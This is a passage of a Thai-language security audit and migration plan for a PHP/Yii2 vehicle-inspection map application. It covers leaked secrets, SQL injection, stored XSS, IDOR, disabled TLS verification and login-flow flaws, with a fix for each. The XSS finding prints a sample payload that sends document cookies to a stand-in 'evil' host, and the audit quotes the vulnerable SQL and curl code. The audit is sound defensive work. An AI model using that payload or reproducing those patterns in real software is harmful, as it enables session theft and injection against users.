**ผลกระทบ:** `cookieValidationKey` รั่ว = ปลอม cookie identity เพื่อ login เป็นใครก็ได้; MySQL root password รั่ว = เข้าฐานข้อมูลได้ตรงถ้าพอร์ตเปิด; Google Maps key ไม่ได้ตั้ง HTTP referrer restriction = ถูกนำไปใช้จนเกินโควตา

**แนวทางแก้ (ตามลำดับ):**
1. **หมุนความลับทั้ง 3 ตัวทันที** — เปลี่ยนรหัส MySQL, generate `cookieValidationKey` ใหม่ (`Yii::$app->security->generateRandomString(32)`), สร้าง Google Maps key ใหม่ + ตั้ง HTTP referrer restriction ที่ Google Cloud Console แล้วลบ key เดิม
2. สร้าง MySQL user เฉพาะแอป (`inspection_app`) สิทธิ์แค่ `SELECT, INSERT, UPDATE, DELETE` บน schema เดียว — **ห้ามใช้ `root`**
3. ย้ายค่าไป environment variable:
```php
// config/db.php
<?php
return [
    'class'    => 'yii\db\Connection',
    'dsn'      => getenv('DB_DSN')  ?: 'mysql:host=localhost;dbname=vehicle_inspection_map',
    'username' => getenv('DB_USER') ?: '',
    'password' => getenv('DB_PASS') ?: '',
    'charset'  => 'utf8mb4',
];
```
4. เพิ่ม `.env`, `config/db.php` ลง `.gitignore` แล้ว commit `config/db.php.example` แทน
5. ล้างประวัติ Git ด้วย `git filter-repo` (ถ้า repo นี้เคย push ขึ้น remote สาธารณะ)

**ปลายทาง Nuxt 4:** `runtimeConfig` ทั้งหมด — Google Maps key ต้องอยู่ใน `runtimeConfig.public` แต่ **ต้องตั้ง referrer restriction ที่ Google Console เสมอ**

---

### SEC-4 🟠 HIGH — SQL Injection

**ไฟล์:** `controllers/ReportController.php:56-57`
```php
$query = PblPerson::find()
    ->where("DATE(CREATE_AT) >= '$model->START_DATE' AND DATE(CREATE_AT) <='$model->END_DATE' AND CREATE_OFF_LOC_CODE ='$model->OFF_LOC_CODE' ");
```
ค่าทั้ง 3 มาจาก `$model->load(Yii::$app->request->post())` โดยตรง ต่อ string เข้า SQL

**สถานะปัจจุบัน:** action นี้ **ยังไม่ทำงาน** (class `PblPerson`, `Entryform`, `ActiveDataProvider` ไม่มี `use` และไม่มีไฟล์) → ยังไม่ถูก exploit ได้ **แต่ห้ามนำ pattern นี้ไปใช้ต่อเด็ดขาด**

**แนวทางแก้:** ลบ `ReportController.php` ทิ้ง (dead code) หรือถ้าจะเก็บไว้:
```php
$query = PblPerson::find()->where([
    'and',
    ['>=', 'DATE(CREATE_AT)', $model->START_DATE],
    ['<=', 'DATE(CREATE_AT)', $model->END_DATE],
    ['CREATE_OFF_LOC_CODE' => $model->OFF_LOC_CODE],
]);
```

---

### SEC-5 🟠 HIGH — Stored XSS ใน Google Maps InfoWindow

**ไฟล์:** `views/inspection/all-map.php:52-57`, `views/inspection/find.php:53-58`, `views/location/view.php:82-87`
```php
'content' => '<h5>'.$s->name . '</h5>... <td>' . $s->getAddress() . '</td>...'
```
`name`, `addr`, `tel`, `province_ab` มาจาก DB (เจ้าหน้าที่กรอกผ่าน `location/update` ซึ่ง**ไม่มี auth** → ผู้ใช้ภายนอกเขียนได้) ถูก concat เป็น HTML **โดยไม่ผ่าน `Html::encode()`**

**Payload ตัวอย่าง:** ตั้งชื่อ ตรอ. เป็น `<img src=x onerror="fetch('//evil/?c='+document.cookie)">` → ทำงานทันทีที่มีคนเปิดแผนที่สาธารณะ

**แนวทางแก้:**
```php
'content' => '<h5>' . Html::encode($s->name) . '</h5>
    <table class="table table-bordered">
    <tr><td>ที่อยู่</td><td>' . Html::encode($s->getAddress()) . '</td></tr>
    <tr><td>Lat</td><td>' . Html::encode($s->lat) . '</td></tr>
    <tr><td>Long</td><td>' . Html::encode($s->lng) . '</td></tr>
    </table>' . Html::a('Go To Google Map', "https://www.google.com/maps/search/?api=1&query={$s->lat},{$s->lng}", ['class' => 'btn btn-success', 'target' => '_blank', 'rel' => 'noopener noreferrer'])
```
**ปลายทาง Nuxt 4:** ใช้ `{{ }}` interpolation ของ Vue (escape อัตโนมัติ) — **ห้ามใช้ `v-html` กับข้อมูลจาก DB**

---

### SEC-6 🟡 MEDIUM — IDOR บน `deletefile-ajax`

**ไฟล์:** `LocationController.php:305-321`, `JobController.php:387-403`
`Uploads::findOne(post('key'))` แล้วลบทันที — ไม่เช็ค auth, ไม่เช็คว่าไฟล์นั้นเป็นของ record ที่ผู้ใช้มีสิทธิ์แก้ไข → ส่ง `key` ไล่เลขก็ลบรูปทั้งระบบได้

**แนวทางแก้:** เช็ค auth (SEC-1) + verify ว่า `Uploads.ref` ตรงกับ record ที่ผู้ใช้เป็นเจ้าของ/มีสิทธิ์ ก่อนลบ

---

### SEC-7 🟡 MEDIUM — Open Proxy + ปิด TLS Verification

**ไฟล์:** `controllers/Apiv6Controller.php:40-42`
```php
curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, false);
curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, false);
```
+ ไม่มี auth บน endpoint + `key` คำนวณจากวันที่ (ใครอ่านโค้ดก็สร้างเองได้) + ปลอม `Referer` เพื่อผ่านการตรวจของ API ปลายทาง

**ผลกระทบ:** ใครก็ยิง `GET /apiv6/data-link?datalink=<อะไรก็ได้>` ผ่านเซิร์ฟเวอร์นี้ไปยัง `api.dlt.go.th` ได้ (ระบบนี้กลายเป็น proxy ปกปิดตัวตน) + เสี่ยง MITM เพราะไม่ verify certificate

**แนวทางแก้:**
```php
curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, 2);
curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, true);
curl_setopt($curl, CURLOPT_TIMEOUT, 10);
```
+ ใส่ `AccessControl` (`roles => ['@']`) + rate limit + validate รูปแบบ `$datalink` ด้วย regex whitelist + ย้าย shared secret ไป env

---

### SEC-8 🟡 MEDIUM — การจัดการรหัสผ่านใน Login Flow

**ไฟล์:** `controllers/SiteController.php:139-219`

| ปัญหา | บรรทัด | ผลกระทบ |
|---|---|---|
| ส่งรหัสผ่าน plaintext ไป SSO API แล้ว **re-hash เก็บในเครื่องทุกครั้ง** | 171, 188 | ระบบนี้เก็บสำเนา credential ที่ควรอยู่ที่ SSO เท่านั้น — ฐานข้อมูลรั่ว = รหัสผ่านเจ้าหน้าที่ทั้งหมดถูก crack ได้ |
| เขียน SSO `accessToken` ลงคอลัมน์ `password_reset_token` | 174, 191 | `findByPasswordResetToken()` จะ parse `accessToken` เป็น token reset → ตรรกะ reset password พัง |
| ไม่เช็ค return ของ `$user->save()` | 184, 200 | validation fail แล้วเงียบ — ผู้ใช้ login ไม่ได้โดยไม่มีข้อความ |
| บังคับ `status = 10` ทุกครั้ง | 183, 199 | บัญชีที่ถูกระงับถูก **เปิดใช้งานคืนอัตโนมัติ** |
| ไม่มี rate limit / lockout | ทั้ง action | brute force ได้ไม่จำกัด |
| `enableAutoLogin` + 30 วัน | `config/web.php:56`, `LoginForm.php:81` | session อายุยาวเกินมาตรฐานระบบราชการ |
| ไม่มี audit log | ทั้ง action | ไม่ทราบว่าใคร login สำเร็จ/ล้มเหลวเมื่อไร (ขัด PDPA) |

**แนวทางแก้ (ปลายทาง Nuxt 4):** ไม่เก็บ `password_hash` ของผู้ใช้ SSO เลย — เก็บเฉพาะ `sso_subject_id` + refresh token ที่เข้ารหัส, JWT อายุ 15 นาที + refresh token 8 ชั่วโมง (rotate), rate limit 5 ครั้ง/นาที/IP, บันทึก audit ทุก login attempt

---

### SEC-9 🟡 MEDIUM — LINE Notify API ที่ปิดบริการแล้ว

**ไฟล์:** `controllers/JobController.php:406-416` — เรียก `https://notify-api.line.me/api/notify` ซึ่ง **LINE ปิดบริการตั้งแต่ 31 มี.ค. 2568**
+ ใช้ `file_get_contents()` กับ URL ภายนอกโดยไม่มี timeout → request ค้างได้
+ token เก็บใน DB ตาราง `line_token` ซึ่งแก้ผ่าน `/line-token/update` **โดยไม่ต้อง login** (SEC-1)

**แนวทางแก้:** ย้ายไป LINE Messaging API (push message) หรือถ้า Module D จะถูกตัดทิ้ง (ข้อ 11.1) ก็ลบทั้งชุด

---

## 9. Migration Checklist — เรียงตามความเสี่ยง (ต่ำ → สูง)

### 🔒 Pre-flight (ต้องเสร็จก่อน Phase 1 — แก้ในระบบ Yii2 เดิม)
| # | งาน | อ้างอิง |
|---|---|---|
| P-0 | หมุน credential ทั้ง 3 ตัว + ย้ายไป env + `.gitignore` | SEC-3 |
| P-1 | ใส่ `AccessControl` ทุก controller (BaseAuthController) | SEC-1 |
| P-2 | Validate การอัปโหลด + `.htaccess` ปิด PHP ใน `web/photo/` | SEC-2 |
| P-3 | `Html::encode()` ใน InfoWindow ทั้ง 3 ไฟล์ | SEC-5 |
| P-4 | ลบ `ReportController.php` (dead code + SQL injection pattern) | SEC-4 |
| P-5 | เปิด TLS verification ใน `Apiv6Controller` + ใส่ auth | SEC-7 |
| P-6 | Migrate MySQL charset `utf8` → `utf8mb4_unicode_ci` + verify ก-ฮ/สระ/วรรณยุกต์ | §6 |

### 🟢 ความเสี่ยงต่ำ — เริ่ม Phase 1 ที่นี่
| # | Module | เหตุผลที่เสี่ยงต่ำ | Endpoint / Page |
|---|---|---|---|
| M-1 | **Master data: `type_check`** | ตาราง 3 คอลัมน์, ไม่มี relation ขาเข้าที่ซับซ้อน, CRUD ล้วน | `GET/POST/PUT/DELETE /api/type-checks` · `/master/type-check` |
| M-2 | **Master data: `open_time`** | เหมือน M-1 | `/api/open-times` · `/master/open-time` |
| M-3 | **Lookup: `tabt_location` search** | read-only, 1 query, ไม่มี write | `GET /api/locations/search?q=` · `<LocationAutocomplete>` |
| M-4 | **Public map (`inspection/all-map`)** | read-only, ไม่มี auth อยู่แล้ว, ผู้ใช้เห็นผลชัด | `GET /api/inspections/map` · `/map` |

### 🟡 ความเสี่ยงกลาง
| # | Module | ความเสี่ยง | หมายเหตุ |
|---|---|---|---|
| M-5 | **Inspection list + search (GridView)** | ต้องทำ sort/filter/pagination ผ่าน API ให้ตรงกับ `andFilterWhere` เดิม | ต้องมี column whitelist กัน SQL injection |
| M-6 | **Location CRUD (ไม่รวมรูป)** | validation 15 rules + relation 3 ตาราง | Zod schema ต้อง mirror `rules()` ทุกข้อ |
| M-7 | **Config management** | admin-only, กระทบ auth flow | ต้อง audit log ทุกการแก้ไข |
| M-8 | **Dashboard admin (นับตาม type_check)** | 1 aggregate query | ผลลัพธ์ต้องตรงเป๊ะกับ SQL เดิม |

### 🔴 ความเสี่ยงสูง — ทำท้ายสุด
| # | Module | ความเสี่ยง |
|---|---|---|
| M-9 | **File upload + thumbnail + gallery** | ต้อง migrate ไฟล์จริง `web/photo/**` (มี ~หลายพันโฟลเดอร์) + mapping ตาราง `uploads` + เปลี่ยน path serving ทั้งหมด + สร้าง thumbnail ใหม่ |
| M-10 | **Auth / SSO bridge** | ผู้ใช้ทุกคนได้รับผลกระทบ; ต้องเทียบ upsert logic กับ SSO ทีละกรณี; ต้องแก้ปัญหา SEC-8 ไปพร้อมกัน |
| M-11 | **RBAC ใหม่ทั้งระบบ** | ไม่มีของเดิมให้เทียบ ต้องออกแบบ + ให้เจ้าของระบบอนุมัติ matrix ก่อน |
| M-12 | **Module D (Helpdesk)** | ยังไม่ตัดสินใจว่าจะย้ายหรือทิ้ง (ข้อ 11.1) + LINE Notify ตายแล้ว |

---

## 10. Diff Summary ที่วางแผนไว้ (ภาพรวมก่อนลงมือ)

| ส่วน | คงเดิม 100% | เปลี่ยน | เหตุผล |
|---|---|---|---|
| Validation rules | ✅ ทุกข้อ (แปลงเป็น Zod แบบ 1:1) | — | Business logic ต้องเหมือนเดิม |
| ผลลัพธ์ query / การนับ | ✅ | — | ต้องผ่าน parity test |
| Redirect ตาม role | ✅ ตรรกะเดิม | ย้ายไป middleware | รวมโค้ดที่กระจาย (DUP-6) |
| UI | ❌ | Tailwind + DLT CI ใหม่ทั้งหมด | ตามโจทย์ |
| Authorization | ❌ | เพิ่มใหม่ทุก endpoint | ของเดิมไม่มี (SEC-1) |
| File storage path | ❌ | `web/photo/` → `storage/photo/` | ของเดิมอยู่ใน public (SEC-2) |
| `MyDate::getShort()` | ❌ | แก้ bug ก.ค.→01 และเลิกใช้ `ereg_replace` | ของเดิมพังบน PHP 7+ (§6) |
| ReportController | ❌ | ลบทิ้ง | dead code + SQL injection |
| `InspectionLocation` / `MapLocation` | ❌ | รวมเป็น schema เดียว | ซ้ำซ้อน (DUP-5) — รอคำตอบข้อ 11.3 |

---

## 11. ❓ คำถามที่ต้องได้คำตอบก่อนเริ่ม Phase 1 (ห้ามเดา ตามกฎข้อ 3)

**11.1 — ขอบเขต Module D (Helpdesk)**
`JobController`, `SystemListController`, `LineTokenController`, `ManualController`, `ReportController` + ตาราง `job_request`, `system_list`, `line_token`, `manual` ดูเหมือนถูกคัดลอกมาจากระบบ Helpdesk คนละตัว ไม่เกี่ยวกับ "แผนที่ ตรอ."
→ **ย้ายมาด้วย / ทิ้ง / แยกเป็นอีกโปรเจกต์?**

**11.2 — ตรรกะ upsert ผู้ใช้ตอน login ขัดแย้งกันเอง**
`SiteController.php:169` ค้นด้วย `['username' => $data['id']]` (เลขบัตร/รหัสพนักงานจาก SSO)
แต่ `SiteController.php:187` ตอนสร้างใหม่ set `username = $model->username` (ที่ผู้ใช้พิมพ์)
→ ผลคือ **เจอ user เดิมไม่ได้ จะสร้างซ้ำทุกครั้งที่ login** ถ้า `data.id ≠ username`
→ **`username` ควรเป็นค่าไหน — `data.id`, `data.username`, หรือค่าที่ผู้ใช้พิมพ์?**

**11.3 — `vehicle_inspection` vs `inspection_location`**
สองตาราง โครงสร้างเกือบเหมือนกัน เก็บ "สถานตรวจสภาพรถ" เหมือนกัน
- `vehicle_inspection` → ใช้ในแผนที่สาธารณะ (`all-map`) + dashboard
- `inspection_location` → ใช้ในหน้าจัดการของเจ้าหน้าที่ (`location/*`) มีรูปภาพ + `loc_code` + `opentime`
→ **ตารางไหนคือ source of truth? รวมเป็นตารางเดียวได้ไหม หรือ `vehicle_inspection` คือข้อมูล import จากระบบกลางที่ห้ามแก้?**

**11.4 — RBAC ที่ต้องการจริง**
ปัจจุบันมีแค่ `role = 10` / `role = 99` และไม่มี AccessControl
→ **ต้องการ role อะไรบ้างในระบบใหม่?** ข้อเสนอเบื้องต้น: `public` (ดูแผนที่) · `officer` (แก้ ตรอ. เฉพาะ `offLocCode` ของตน) · `supervisor` (แก้ได้ทั้งเขต) · `admin` (จัดการผู้ใช้ + config)
→ และ **เจ้าหน้าที่ควรถูกจำกัดให้แก้ได้เฉพาะ ตรอ. ในสำนักงานขนส่งของตน (`user.offLocCode`) หรือไม่?** (ปัจจุบันไม่มีการจำกัด)

**11.5 — หน้าแผนที่สาธารณะ ต้อง login หรือไม่**
`inspection/find`, `inspection/all-map` ปัจจุบันเข้าได้โดยไม่ต้อง login (เพราะไม่มี AccessControl) แต่ `site/index` บังคับ redirect ไป login
→ **ประชาชนควรเข้าดูแผนที่ได้โดยไม่ต้อง login ใช่หรือไม่?** (คำตอบกำหนดว่า M-4 จะเป็น public API หรือไม่)

**11.6 — SSO Endpoint**
URL ของ auth API เก็บใน DB (`config.code='A002'`) ไม่ได้อยู่ในโค้ด
→ **ขอ URL + spec ของ API (request/response schema) เพื่อสร้าง contract test ใน Phase 2**

---

## 12. Dependencies ที่จะเพิ่มใน Nuxt 4 (เฉพาะที่ใช้จริง)

| Package | เหตุผลที่ต้องใช้ |
|---|---|
| `@pinia/nuxt` | client state — แทน session flash message (DUP ของ sweetalert2) |
| `zod` | validation schema ใช้ร่วม client/server — แทน Yii2 `rules()` |
| `@nuxtjs/tailwindcss` | UI ตาม DLT CI — แทน Bootstrap 4 + AdminLTE |
| `@vueuse/core` | `useGeolocation` สำหรับหาตำแหน่งผู้ใช้บนแผนที่ |
| `mysql2` | ต่อ MySQL จาก Nitro (parameterized query) — **ไม่ต้องใช้ `ibm_db`** เพราะไม่มี DB2 |
| `jose` | ออก/ตรวจ JWT สำหรับ auth bridge (Phase 1) |
| `sharp` | สร้าง thumbnail 250px — แทน `yurkinx/yii2-image` (GD) |
| `nuxt-csurf` | CSRF protection สำหรับ Nitro POST/PUT/DELETE |
| `pino` | structured log + audit trail (PDPA) |

**ไม่ต้องใช้:** `exceljs` (ไม่มี Excel export เดิม), `ibm_db` (ไม่มี DB2), PDF library ฝั่ง Node (ไม่มี PDF generation เดิม)

---

## ภาคผนวก A — ไฟล์ที่พังอยู่แล้วในระบบปัจจุบัน (พบระหว่างวิเคราะห์)

| ไฟล์ | ปัญหา | ผลที่เกิด |
|---|---|---|
| `controllers/ReportController.php` | อ้าง `Booking`, `BookingSearch`, `PblPerson`, `Entryform`, `ActiveDataProvider` ที่ไม่มีอยู่ | ทุก action → fatal error |
| `controllers/InspectionController.php:53` | ใช้ `InspectionLocationSearch` โดยไม่มี `use` | `actionFind` → fatal error |
| `controllers/InspectionController.php:68-72` | view `province-map.php` ไม่มีอยู่ | `actionProvinceMap` → 500 |
| `controllers/LocationController.php:98` | view `line.php` ไม่มีอยู่ | `actionCreate` → 500 (สร้างข้อมูลใหม่ไม่ได้) |
| `models/MyDate.php:26` | `ereg_replace()` ถูกถอดออกตั้งแต่ PHP 7 | `getShort()` → fatal error |
| `models/MyDate.php:28,34` | `case 'ก.ค.'` ซ้ำ 2 ครั้ง | ก.ค. ถูกแปลงเป็น `01` (มกราคม) |
| `models/InspectionLocation.php:90,103,113` | ใช้ `UploadedFile`, `ArrayHelper`, `Html` โดยไม่มี `use` | `uploadMultiple()`, `getPhotosViewer()` → fatal error |
| `index.php` (root) | redirect ด้วย `<script>window.location` | ผู้ใช้ที่ปิด JS เข้าระบบไม่ได้ — ควรใช้ web server rewrite |
